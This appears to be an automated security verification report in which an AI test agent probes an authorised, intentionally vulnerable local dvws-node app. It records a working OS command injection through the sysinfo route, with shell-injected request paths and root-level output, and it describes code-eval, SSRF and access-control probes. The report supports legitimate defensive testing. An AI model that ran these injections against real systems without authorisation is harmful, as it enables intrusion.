# Verification report

- **Target:** http://127.0.0.1:32768 (local) · build unknown
- **Assessment:** /home/runner/work/appsec-analyzer-test/appsec-analyzer-test/results/dvws-node/standard/20270101-112717_dev_ccd4ab9b/appsec-assessment-dvws-node-standard.yaml · [the Analyzer's report](../../../../../../results/dvws-node/standard/20270101-112717_dev_ccd4ab9b/appsec-assessment-dvws-node-standard.html)
- **Run:** 2027-01-01 16:53 CET · AppSec Verifier 0.1.2.dev0 (21e7aeab, 2027-01-01) · model claude-sonnet-5 · effort low
- **Mode:** intrusive, writes allowed; what the test created stays on the target
- **Scope:** scope file of appsec-analyzer-test suite
- **Authorisation:** confirmed (ci-flag) at 2027-01-01 16:53 CET
- **Run plan:** made by the model before the first test, see [the plan](#run-plan)
- **Evidence:** the proofs of concept and screenshots may show target data; review before sharing.

## This run

- **Coverage** 9/9 scheduled findings started (100%) · 12/13 runs including variants
- **Confirmed in code, no runtime result** 4 insufficient evidence · 4 no progress · 3 other (by attempt)
- **Test agent** 128 model calls · 1540.93s · $2.2873 at API prices
- **Technical QA** 9 model calls · 116.09s · $0.3455 at API prices
- **Presentation** 3 model calls · 31.88s · $0.0543 at API prices
- **Evidence QA** 1 model call · 2.47s · $0.0333 at API prices

## Summary

🟥 **1 verified** · 🟦 8 confirmed in code · 9 of 63 findings selected · no rating changed

**Confirmed by assessment severity** 1 critical

**Findings requiring review (2)**

- [T-040](#t-040) · Technical QA needs attention
- [T-038](#t-038) · Technical QA needs attention

**Coverage by category**

| Category | Selected | Tested | Verified | Confirmed in code | Negative | Undecided | Blocked | Other untested |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| Command injection | 1 | 1 | 1 | 0 | 0 | 0 | 0 | 0 |
| Code injection | 1 | 1 | 0 | 1 | 0 | 0 | 0 | 0 |
| Server-Side Request Forgery (SSRF) | 1 | 1 | 0 | 1 | 0 | 0 | 0 | 0 |
| Access control | 5 | 5 | 0 | 5 | 0 | 0 | 0 | 0 |
| Path traversal | 1 | 1 | 0 | 1 | 0 | 0 | 0 | 0 |

Negative covers tests that did not reproduce the weakness or were blocked by a control. Blocked findings lacked prerequisites or write permission. Verified includes findings shown without exploit. Confirmed in code covers findings the static analysis confirmed and the runtime test gave no result for.

### Command injection · 1 of 1 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified (2 variants)** | [T-004](#t-004) · OS command injection in sysinfo route — notes.js:69 | 🔴 Critical | Each control's freshly computed result appeared in its own answer. |

### Code injection · 0 of 1 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟦 Confirmed in code (2 locations) | [T-007](#t-007) · Remote code execution | 🟠 High | Runtime test: no result. No proof: the test ran, but an unknown name did not raise an evaluation error; the input may not be evaluated as code, or its errors are answered like ordinary ones. |

### Server-Side Request Forgery (SSRF) · 0 of 1 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟦 Confirmed in code (2 variants) | [T-032](#t-032) · Unauthenticated XML-RPC CheckUptime server-side request forgery — server.js:29 | 🟠 High | Runtime test: no result. Agent stuck: the Verifier refused its steps repeatedly, the last a request the Verifier refused. A new run may get further. |

### Access control · 0 of 5 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟦 Confirmed in code (2 locations) · Technical QA needs attention | [T-040](#t-040) · Missing authentication on SOAP user service and XML-RPC routes | 🟠 High | Runtime test: no result. Agent's assessment: The SOAP /dvwsuserservice handler requires a raw XML-formatted request body, and the XML-RPC /xmlrpc handler requires a raw XML-RPC-serialized body with content-type text/xml  |
| 🟦 Confirmed in code · Technical QA needs attention | [T-038](#t-038) · Unauthenticated passphrase lookup by username — passphrase.js:17 | 🟠 High | Runtime test: no result. No proof: the agent's confirmation failed the proof check: the marker is visible without a login, so the resource is public unless the application itself keeps it to its owner: plan existing with |
| 🟦 Confirmed in code | [T-028](#t-028) · GraphQL user lookup has no authentication or owner check — schema.js:78 | 🟠 High | Runtime test: no result. No proof: the test ran, but the request as account-1 was not answered with content. |
| 🟦 Confirmed in code | [T-037](#t-037) · GraphQL note lookup ignores the note owner — schema.js:86 | 🟠 High | Runtime test: no result. Agent's assessment: Source confirms noteFindbyId resolver (schema.js:85-87) calls Note.findById(args.id) with no ownership/auth check, matching the finding. |
| 🟦 Confirmed in code | [T-060](#t-060) · SOAP user directory has no authentication or role check — user-service.js:54 | 🟡 Medium | Runtime test: no result. Agent's assessment: The route requires a raw text/xml request body parsed by bodyParser.text middleware, but the available http_request tool only sends JSON or form-encoded bodies, which an earli |

### Path traversal · 0 of 1 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟦 Confirmed in code | [T-016](#t-016) · Path traversal — files.js:81 | 🟠 High | Runtime test: no result. Agent stuck: it kept repeating a step it had already taken. A new run may get further. |

🟦 confirmed in code by the static analysis of AppSec Analyzer, without a result of the runtime test · 🟥 verified, also without exploit · 🟧 undecided with supporting evidence · 🟨 undecided · ⬜ not verified: the tested requests did not show the weakness, which does not mean it is absent · ▫ not tested. Severity as in the assessment: 🔴 Critical, 🟠 High, 🟡 Medium, 🟢 Low.

## Tested findings

### Command injection

<a id="t-004"></a>
#### 🟥 T-004 · OS command injection in sysinfo route — notes.js:69

**Verified** · confidence medium · 🔴 Critical, unchanged

**What the test showed:** Each control's freshly computed result appeared in its own answer.

**Limits:** 1 of 2 variants tested. Result based on variant variant-001. Only the cited requests are covered. Further effects such as a login bypass require separate proof.

[test details](#details-t-004)

##### 🟥 Variant variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🔴 Critical, unchanged | CWE-78 · injection | not-reviewed | 2027-01-01 16:54 CET | [F-004](../../../../../../results/dvws-node/standard/20270101-112717_dev_ccd4ab9b/appsec-assessment-dvws-node-standard.html#t-004) |

**What the test showed:** OS command injection through command, because the answer holds the result of an expression sent in command.

- ✓ **Why this proves it:** Each answer holds the result of an expression the Verifier generated at random for it, so the backend evaluated the input.
- ✓ **All steps:** baseline input, steps 4, 9: 200; true condition, steps 5, 7, 10, 12: its result returned; false condition, steps 6, 8, 11, 13: its result returned. The Verifier generated the values at random.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** cited requests only
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **4** | `GET /api/v2/sysinfo/id` | account-1 | 200, 52 bytes |
| **5** | `GET /api/v2/sysinfo/id%3B%20echo%20%24%28%288655%2A4872%29%29` | account-1 | 200, 65 bytes |
| **6** | `GET /api/v2/sysinfo/id%3B%20echo%20%24%28%288655%2B4872%29%29` | account-1 | 200, 62 bytes |
| **7** | `GET /api/v2/sysinfo/id%3B%20echo%20%24%28%288655%2A4873%29%29` | account-1 | 200, 65 bytes |
| **8** | `GET /api/v2/sysinfo/id%3B%20echo%20%24%28%288655%2B4873%29%29` | account-1 | 200, 62 bytes |
| **9** | `GET /api/v2/sysinfo/id` | account-1 | 200, 52 bytes |
| **10** | `GET /api/v2/sysinfo/id%3B%20echo%20%24%28%288655%2A4872%29%29` | account-1 | 200, 65 bytes |
| **11** | `GET /api/v2/sysinfo/id%3B%20echo%20%24%28%288655%2B4872%29%29` | account-1 | 200, 62 bytes |
| **12** | `GET /api/v2/sysinfo/id%3B%20echo%20%24%28%288655%2A4873%29%29` | account-1 | 200, 65 bytes |
| **13** | `GET /api/v2/sysinfo/id%3B%20echo%20%24%28%288655%2B4873%29%29` | account-1 | 200, 62 bytes |

##### Evidence images

![Evidence image evidence/T-004-a05eccb11ac0524d-os-command-injection-in-sysinfo-route-http-1.png](evidence/T-004-a05eccb11ac0524d-os-command-injection-in-sysinfo-route-http-1.png)

![Evidence image evidence/T-004-a05eccb11ac0524d-os-command-injection-in-sysinfo-route-http-2.png](evidence/T-004-a05eccb11ac0524d-os-command-injection-in-sysinfo-route-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-004-a05eccb11ac0524d-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 7, 8, 11, 12, 13.

```text
Test agent's account: The sysinfo route concatenates the unsanitized :command path parameter into a shell command executed via child_process.exec. By injecting 'id; echo $((8655*4872))' as the command segment, the shell evaluated the arithmetic expression and returned 42167160 in the response body, and the command's output shows the process runs as uid=0(root). This confirms unauthenticated (token-only) arbitrary OS c…
```

**Normal request · step 4** · `GET /api/v2/sysinfo/id` as account-1 → 200, 52 bytes

```text
Test agent: Baseline request with harmless command 'id'
⟦uid=0(root) gid=0(root) groups=0(root)⟧: Command executes with root privileges
```

```http
GET /api/v2/sysinfo/id HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

"Hostname: ⟦uid=0(root) gid=0(root) groups=0(root)⟧\n"
```

**Attack · step 5** · `GET /api/v2/sysinfo/id%3B%20echo%20%24%28%288655%2A4872%29%29` as account-1 → 200, 65 bytes

```text
Test agent: Injected shell arithmetic true-condition payload via :command
Verifier's observation: its result returned
⟦GET /api/v2/sysinfo/id; echo $((8655*4872)) HTTP/1.1⟧: Shell metacharacters and arithmetic injected in command segment
⟦42167160 -a⟧: Shell-evaluated arithmetic result reflected in output, proving code execution
```

```http
⟦GET /api/v2/sysinfo/id; echo $((8655*4872)) HTTP/1.1⟧

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

"Hostname: uid=0(root) gid=0(root) groups=0(root)\n⟦42167160 -a⟧\n"
```

**Control · step 6** · `GET /api/v2/sysinfo/id%3B%20echo%20%24%28%288655%2B4872%29%29` as account-1 → 200, 62 bytes

```text
Test agent: Complementary false-condition arithmetic control, different result
Verifier's observation: its result returned
```

```http
GET /api/v2/sysinfo/id; echo $((8655+4872)) HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

"Hostname: uid=0(root) gid=0(root) groups=0(root)\n13527 -a\n"
```

**Control · step 9** · `GET /api/v2/sysinfo/id` as account-1 → 200, 52 bytes

```text
Test agent: Repeat baseline, second pair, consistent
```

```http
GET /api/v2/sysinfo/id HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

"Hostname: uid=0(root) gid=0(root) groups=0(root)\n"
```

**Outcome · step 10** · `GET /api/v2/sysinfo/id%3B%20echo%20%24%28%288655%2A4872%29%29` as account-1 → 200, 65 bytes

```text
Test agent: Repeated true-condition injection confirms stable arbitrary command execution as root
Verifier's observation: its result returned
```

```http
GET /api/v2/sysinfo/id; echo $((8655*4872)) HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

"Hostname: uid=0(root) gid=0(root) groups=0(root)\n42167160 -a\n"
```

**Attack · step 7** (true condition, second form) · `GET /api/v2/sysinfo/id%3B%20echo%20%24%28%288655%2A4873%29%29` as account-1 → 200, 65 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 4: same status 200; the answer differs (52 → 65 characters).
```

```http
GET /api/v2/sysinfo/id%3B%20echo%20%24%28%288655%2A4873%29%29 HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

"Hostname: uid=0(root) gid=0(root) groups=0(root)\n⟦42175815⟧ -a\n"
```

**Attack · step 8** (false condition, second form) · `GET /api/v2/sysinfo/id%3B%20echo%20%24%28%288655%2B4873%29%29` as account-1 → 200, 62 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 4: same status 200; the answer differs (52 → 62 characters).
```

```http
GET /api/v2/sysinfo/id%3B%20echo%20%24%28%288655%2B4873%29%29 HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

"Hostname: uid=0(root) gid=0(root) groups=0(root)\n⟦13528⟧ -a\n"
```

**Attack · step 11** (false condition) · `GET /api/v2/sysinfo/id%3B%20echo%20%24%28%288655%2B4872%29%29` as account-1 → 200, 62 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 4: same status 200; the answer differs (52 → 62 characters).
```

```http
GET /api/v2/sysinfo/id%3B%20echo%20%24%28%288655%2B4872%29%29 HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

"Hostname: uid=0(root) gid=0(root) groups=0(root)\n⟦13527⟧ -a\n"
```

**Attack · step 12** (true condition, second form) · `GET /api/v2/sysinfo/id%3B%20echo%20%24%28%288655%2A4873%29%29` as account-1 → 200, 65 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 4: same status 200; the answer differs (52 → 65 characters).
```

```http
GET /api/v2/sysinfo/id%3B%20echo%20%24%28%288655%2A4873%29%29 HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

"Hostname: uid=0(root) gid=0(root) groups=0(root)\n⟦42175815⟧ -a\n"
```

**Attack · step 13** (false condition, second form) · `GET /api/v2/sysinfo/id%3B%20echo%20%24%28%288655%2B4873%29%29` as account-1 → 200, 62 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 4: same status 200; the answer differs (52 → 62 characters).
```

```http
GET /api/v2/sysinfo/id%3B%20echo%20%24%28%288655%2B4873%29%29 HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

"Hostname: uid=0(root) gid=0(root) groups=0(root)\n⟦13528⟧ -a\n"
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/api/v2/sysinfo/:command` as code.
- **Test** — Recorded 10 HTTP responses, including responses to true and false conditions.
- **Result** — Each control's freshly computed result appeared in its own answer.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /api/v2/sysinfo/:command
Responses  baseline 200, 52 B; crafted 200, 65 B · 200, 62 B

the agent said: "The :command path segment of GET /api/v2/sysinfo/:command is concatenated into a shell command via exec without sanitization, allowing arbitrary arithmetic evaluation."
```

</details>

Cross-run key `src/controllers/notes.js|CWE-78` · files: `evidence/T-004-a05eccb11ac0524d-exchanges.json`, `evidence/T-004-a05eccb11ac0524d-poc.har`, `evidence/T-004-a05eccb11ac0524d-os-command-injection-in-sysinfo-route-http-1.png`, `evidence/T-004-a05eccb11ac0524d-os-command-injection-in-sysinfo-route-http-2.png`

##### ▫ Variant variant-002

| Result | Severity | Weakness | In the assessment report |
| --- | --- | --- | --- |
| ▫ **Not tested** | 🔴 Critical, unchanged | CWE-78 · injection | [F-004](../../../../../../results/dvws-node/standard/20270101-112717_dev_ccd4ab9b/appsec-assessment-dvws-node-standard.html#t-004) |

**Why not confirmed:** Not tested: the finding was already confirmed through variant-001.

Cross-run key `src/controllers/notes.js|CWE-78`

### Code injection

<a id="t-007"></a>
#### 🟦 T-007 · Remote code execution

**Confirmed in code** (AppSec Analyzer, static analysis) · 🟠 High, unchanged

Runtime test: no result. No proof: the test ran, but an unknown name did not raise an evaluation error; the input may not be evaluated as code, or its errors are answered like ordinary ones.

**Limits:** 2 of 2 locations tested. Undecided at `src/controllers/integrations.js:108`, `src/controllers/integrations.js:11`. The runtime test neither reproduced the weakness nor ruled it out.

[test details](#details-t-007)

##### 🟦 Location src/controllers/integrations.js:108 · variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-94 · injection | clear | 2027-01-01 16:56 CET | [F-007](../../../../../../results/dvws-node/standard/20270101-112717_dev_ccd4ab9b/appsec-assessment-dvws-node-standard.html#t-007) |

Runtime test: no result. No proof: the test ran, but an unknown name did not raise an evaluation error; the input may not be evaluated as code, or its errors are answered like ordinary ones.

- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 4 | `POST /api/v2/integrations/supplier-orders/import` | account-1 | 400, 43 bytes |
| 5 | `POST /api/v2/integrations/supplier-orders/import` | account-1 | 400, 43 bytes |
| 6 | `POST /api/v2/integrations/supplier-orders/import` | account-1 | 400, 43 bytes |
| 7 | `POST /api/v2/integrations/supplier-orders/import` | account-1 | 400, 43 bytes |
| 8 | `POST /api/v2/integrations/supplier-orders/import` | account-1 | 400, 43 bytes |
| 9 | `POST /api/v2/integrations/supplier-orders/import` | account-1 | 400, 43 bytes |
| 10 | `POST /api/v2/integrations/supplier-orders/import` | account-1 | 400, 43 bytes |
| 11 | `POST /api/v2/integrations/supplier-orders/import` | account-1 | 400, 43 bytes |
| 12 | `POST /api/v2/integrations/supplier-orders/import` | account-1 | 400, 43 bytes |
| 13 | `POST /api/v2/integrations/supplier-orders/import` | account-1 | 400, 43 bytes |
| 14 | `POST /api/v2/integrations/supplier-orders/import` | account-1 | 400, 43 bytes |
| 15 | `POST /api/v2/integrations/supplier-orders/import` | account-1 | 400, 43 bytes |
| 16 | `POST /api/v2/integrations/supplier-orders/import` | account-1 | 400, 43 bytes |
| 17 | `POST /api/v2/integrations/supplier-orders/import` | account-1 | 400, 43 bytes |
| 18 | `POST /api/v2/integrations/supplier-orders/import` | account-1 | 400, 43 bytes |
| … | 9 more in the HAR file | | |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/api/v2/integrations/supplier-orders/import` as code.
- **Test** — Recorded 24 HTTP responses, including responses to syntax-breaking and balanced inputs, unknown and known names.
- **Result** — an unknown name did not raise an evaluation error; the input may not be evaluated as code, or its errors are answered like ordinary ones.
- **Runtime test** — no result. No proof: the test ran, but an unknown name did not raise an evaluation error; the input may not be evaluated as code, or its errors are answered like ordinary ones.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /api/v2/integrations/supplier-orders/import
Responses  crafted 400

the agent said: "The !js/function YAML tag's source is executed as real JavaScript code (new Function) with access to require/process; referencing a known global name succeeds while an unknown name causes a ReferenceError, which the handler's catch turns into a 400 response with a different error detail than a successful 201 import, proving code evaluation of the tag body (CWE-94) without destructive effects."

experiment check: an unknown name did not raise an evaluation error; the input may not be evaluated as code, or its errors are answered like ordinary ones
```

</details>

Cross-run key `src/controllers/integrations.js|code-eval` · files: `evidence/T-007-b3439fbbeafb9747-poc.har`, `evidence/T-007-b3439fbbeafb9747-remote-code-execution-http-1.png`

##### 🟦 Location src/controllers/integrations.js:11

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-94 · injection | not-reviewed | 2027-01-01 17:17 CET | [F-007](../../../../../../results/dvws-node/standard/20270101-112717_dev_ccd4ab9b/appsec-assessment-dvws-node-standard.html#t-007) |

Runtime test: no result. Agent stuck: the Verifier refused its steps repeatedly, the last a test plan the Verifier refused. A new run may get further.

- **Saved runtime verdict:** `inconclusive`

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input as code.
- **Test** — No HTTP request was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent stuck: the Verifier refused its steps repeatedly, the last a test plan the Verifier refused.

Cross-run key `src/controllers/integrations.js|code-eval`

### Server-Side Request Forgery (SSRF)

<a id="t-032"></a>
#### 🟦 T-032 · Unauthenticated XML-RPC CheckUptime server-side request forgery — server.js:29

**Confirmed in code** (AppSec Analyzer, static analysis) · 🟠 High, unchanged

Runtime test: no result. Agent stuck: the Verifier refused its steps repeatedly, the last a request the Verifier refused. A new run may get further.

**Limits:** 2 of 2 variants tested. The runtime test neither reproduced the weakness nor ruled it out.

[test details](#details-t-032)

##### 🟦 Variant variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-918 · SSRF | not-reviewed | 2027-01-01 16:57 CET | [F-032](../../../../../../results/dvws-node/standard/20270101-112717_dev_ccd4ab9b/appsec-assessment-dvws-node-standard.html#t-032) |

Runtime test: no result. Agent stuck: the Verifier refused its steps repeatedly, the last a request the Verifier refused. A new run may get further.

- **Saved runtime verdict:** `inconclusive`

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — No HTTP response was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent stuck: the Verifier refused its steps repeatedly, the last a request the Verifier refused.

Cross-run key `src/services/xml-rpc/server.js|CWE-918`

##### 🟦 Variant variant-002

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-918 · SSRF | not-reviewed | 2027-01-01 17:18 CET | [F-032](../../../../../../results/dvws-node/standard/20270101-112717_dev_ccd4ab9b/appsec-assessment-dvws-node-standard.html#t-032) |

Runtime test: no result. Agent stuck: it kept repeating a step it had already taken. A new run may get further.

- **Saved runtime verdict:** `inconclusive`

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — No HTTP response was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent stuck: it kept repeating a step it had already taken.

Cross-run key `src/services/xml-rpc/server.js|CWE-918`

### Access control

<a id="t-040"></a>
#### 🟦 T-040 · Missing authentication on SOAP user service and XML-RPC routes

**Confirmed in code** (AppSec Analyzer, static analysis) · 🟠 High, unchanged

**Review** Technical QA needs attention

Runtime test: no result. Agent's assessment: The SOAP /dvwsuserservice handler requires a raw XML-formatted request body, and the XML-RPC /xmlrpc handler requires a raw XML-RPC-serialized body with content-type text/xml or application/xml.

**Limits:** 2 of 2 locations tested. Undecided at `src/services/soap/user-service.js:34`, `src/services/xml-rpc/server.js:38`. The runtime test neither reproduced the weakness nor ruled it out.

[test details](#details-t-040)

##### 🟦 Location src/services/soap/user-service.js:34

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-862 · access control | needs-attention | 2027-01-01 17:02 CET | [F-040](../../../../../../results/dvws-node/standard/20270101-112717_dev_ccd4ab9b/appsec-assessment-dvws-node-standard.html#t-040) |

Runtime test: no result. Agent's assessment: The SOAP /dvwsuserservice handler requires a raw XML-formatted request body, and the XML-RPC /xmlrpc handler requires a raw XML-RPC-serialized body with content-type text/xml or application/xml.

- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **4** | `POST /dvwsuserservice` | anonymous | 500, 147 bytes |
| **5** | `POST /dvwsuserservice` | account-1 | 500, 147 bytes |
| **6** | `POST /dvwsuserservice` | anonymous | 500, 39 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-040-9d4b3ca35235ecbf-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Step 4** · `POST /dvwsuserservice` as anonymous → 500, 147 bytes

```http
POST /dvwsuserservice HTTP/1.1
content-type: application/json

{"raw":"<soapenv:Envelope><soapenv:Body><username>vrf6909cfa7</username></soapenv:Body></soapenv:Envelope>"}

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

ParseError: Reporting error "Unexpected content outside root element: '{"raw":"'" caused Error: Unexpected content outside root element: '{"raw":"'
```

**Step 5** · `POST /dvwsuserservice` as account-1 → 500, 147 bytes

```http
POST /dvwsuserservice HTTP/1.1
authorization: ⟦[identity account-1]⟧
content-type: application/json

{"raw":"<soapenv:Envelope><soapenv:Body><username>vrf6909cfa7</username></soapenv:Body></soapenv:Envelope>"}

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

ParseError: Reporting error "Unexpected content outside root element: '{"raw":"'" caused Error: Unexpected content outside root element: '{"raw":"'
```

**Step 6** · `POST /dvwsuserservice` as anonymous → 500, 39 bytes

```http
POST /dvwsuserservice HTTP/1.1
content-type: application/x-www-form-urlencoded

raw=%3Csoapenv%3AEnvelope%3E%3Csoapenv%3ABody%3E%3Cusername%3Evrf6909cfa7%3C%2Fusername%3E%3C%2Fsoapenv%3ABody%3E%3C%2Fsoapenv%3AEnvelope%3E

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

TypeError: xml.search is not a function
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 3 HTTP responses. Request entries without a recorded response: 2.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent's assessment: The SOAP /dvwsuserservice handler requires a raw XML-formatted request body, and the XML-RPC /xmlrpc handler requires a raw XML-RPC-serialized body with content-type text/xml or application/xml.

Cross-run key `src/services/soap/user-service.js|CWE-862` · files: `evidence/T-040-9d4b3ca35235ecbf-poc.har`, `evidence/T-040-9d4b3ca35235ecbf-missing-authentication-on-soap-user-service-and-xml-rpc-h…`

##### 🟦 Location src/services/xml-rpc/server.js:38 · variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-862 · access control | needs-attention | 2027-01-01 17:22 CET | [F-040](../../../../../../results/dvws-node/standard/20270101-112717_dev_ccd4ab9b/appsec-assessment-dvws-node-standard.html#t-040) |

Runtime test: no result. No proof: the agent's confirmation failed the proof check: declare an access-control plan using an operator-supplied test resource.

- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **6** | `POST /xmlrpc` | anonymous | 400, 383 bytes |
| **7** | `POST /xmlrpc` | account-1 | 400, 383 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-040-90225690f08420ac-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Step 6** · `POST /xmlrpc` as anonymous → 400, 383 bytes

```http
POST /xmlrpc HTTP/1.1
content-type: application/json

{"marker":"vrfc8593ade"}

HTTP/1.1 400 Bad Request
content-type: text/xml; charset=utf-8

<?xml version="1.0"?><methodResponse><fault><value><struct><member><name>faultCode</name><value><int>-32700</int></value></member><member><name>faultString</name><value><string>Parse error: The "chunk" argument must be of type string or an instance of Buffer, TypedArray, or DataView. Received an instance of Object</string></value></member></struct></value></fault></methodResponse>
```

**Step 7** · `POST /xmlrpc` as account-1 → 400, 383 bytes

```http
POST /xmlrpc HTTP/1.1
authorization: ⟦[identity account-1]⟧
content-type: application/json

{"marker":"vrfc8593ade"}

HTTP/1.1 400 Bad Request
content-type: text/xml; charset=utf-8

<?xml version="1.0"?><methodResponse><fault><value><struct><member><name>faultCode</name><value><int>-32700</int></value></member><member><name>faultString</name><value><string>Parse error: The "chunk" argument must be of type string or an instance of Buffer, TypedArray, or DataView. Received an instance of Object</string></value></member></struct></value></fault></methodResponse>
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The request may return another account's data, or answer an anonymous caller, without checking who is asking.
- **Test** — Recorded 2 HTTP responses. Request entries without a recorded response: 3.
- **Result** — The recorded evidence did not pass the proof check.
- **Runtime test** — no result. No proof: the agent's confirmation failed the proof check: declare an access-control plan using an operator-supplied test resource.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
verdict not accepted: declare an access-control plan using an operator-supplied test resource
verdict not accepted: declare an access-control plan using an operator-supplied test resource
```

</details>

Cross-run key `src/services/soap/user-service.js|CWE-862` · files: `evidence/T-040-90225690f08420ac-poc.har`, `evidence/T-040-90225690f08420ac-missing-authentication-on-soap-user-service-and-xml-rpc-h…`

<a id="t-038"></a>
#### 🟦 T-038 · Unauthenticated passphrase lookup by username — passphrase.js:17

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-639 · access control | needs-attention | 2027-01-01 17:08 CET | [F-038](../../../../../../results/dvws-node/standard/20270101-112717_dev_ccd4ab9b/appsec-assessment-dvws-node-standard.html#t-038) |

Runtime test: no result. No proof: the agent's confirmation failed the proof check: the marker is visible without a login, so the resource is public unless the application itself keeps it to its owner: plan existing with records and list_path to show that (VER-087).

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence
- **Deviation:** the owner created its own test resource with POST /api/v2/passphrase, a route the assessment names for this resource outside this finding (VER-043).

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **3** | `POST /api/v2/passphrase` | account-1 | 200, 29 bytes |
| 4 | `GET /api/v2/whoami` | account-1 | 404, 152 bytes |
| 6 | `GET /api/v2/users/profile` | account-1 | 200, 81 bytes |
| **7** | `GET /api/v2/passphrase/suite-alice` | account-1 | 200, 71 bytes |
| **8** | `GET /api/v2/passphrase/suite-alice` | anonymous | 200, 71 bytes |
| **9** | `GET /api/v2/passphrase/suite-alice` | account-2 | 200, 71 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-038-b0ef1dcfdd62e8e0-poc.har`.

